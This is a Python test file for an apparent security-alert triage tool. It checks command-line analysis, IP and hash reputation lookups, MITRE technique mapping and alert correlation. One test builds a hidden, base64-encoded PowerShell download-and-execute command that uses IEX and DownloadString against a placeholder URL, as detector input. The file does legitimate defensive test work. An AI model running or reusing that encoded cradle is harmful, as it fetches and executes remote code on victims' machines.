import base64
import json

from tools import (
    analyze_command_line,
    execute_tool,
    get_mitre_technique,
    get_related_alerts,
    lookup_file_hash,
    lookup_ip_reputation,
    record_alert,
    RECENT_ALERTS,
)


def _enc(ps: str) -> str:
    return base64.b64encode(ps.encode("utf-16-le")).decode()


def test_decodes_encoded_powershell():
    cmd = f"powershell.exe -nop -w hidden -enc {_enc('IEX (New-Object Net.WebClient).DownloadString(\"http://x\")')}"
    r = analyze_command_line(cmd)
    assert "DownloadString" in r["decoded_payload"]
    assert r["risk"] == "critical"
    assert any("download-and-execute" in c for c in r["critical_indicators"])
    assert any("IEX" in i for i in r["indicators"])


def test_truncated_sample_payload_is_partially_decoded():
    r = analyze_command_line("powershell.exe -enc SQBFAFgA...")
    assert r["decoded_payload"] == "IEX"
    assert "note" in r


def test_benign_command_is_low_risk():
    assert analyze_command_line("notepad.exe C:\\notes.txt")["risk"] == "low"


def test_ip_reputation():
    assert lookup_ip_reputation("10.0.0.5")["reputation"] == "internal"
    assert lookup_ip_reputation("203.0.113.66")["reputation"] == "malicious"
    assert lookup_ip_reputation("1.2.3.4")["reputation"] == "unknown"
    assert "error" in lookup_ip_reputation("not-an-ip")


def test_hash_and_mitre():
    assert lookup_file_hash("44D88612FEA8A8F36DE82E1278ABB02F")["verdict"] == "malicious"
    assert "error" in lookup_file_hash("xyz")
    assert get_mitre_technique("t1059.001")["tactic"] == "Execution"
    assert get_mitre_technique("T1110.003")["name"] == "Brute Force"  # parent fallback


def test_related_alerts(sample_alert):
    RECENT_ALERTS.clear()
    other = sample_alert.model_copy(update={"alert_id": "other-1"})
    record_alert(other)
    record_alert(sample_alert)
    r = get_related_alerts(sample_alert.alert_id, host=sample_alert.host.name)
    assert r["related_count"] == 1 and r["alerts"][0]["alert_id"] == "other-1"


def test_execute_tool_errors_do_not_raise(sample_alert):
    out, is_error = execute_tool("no_such_tool", {}, sample_alert)
    assert is_error and "error" in json.loads(out)
    out, is_error = execute_tool("lookup_ip_reputation", {}, sample_alert)  # missing key
    assert is_error
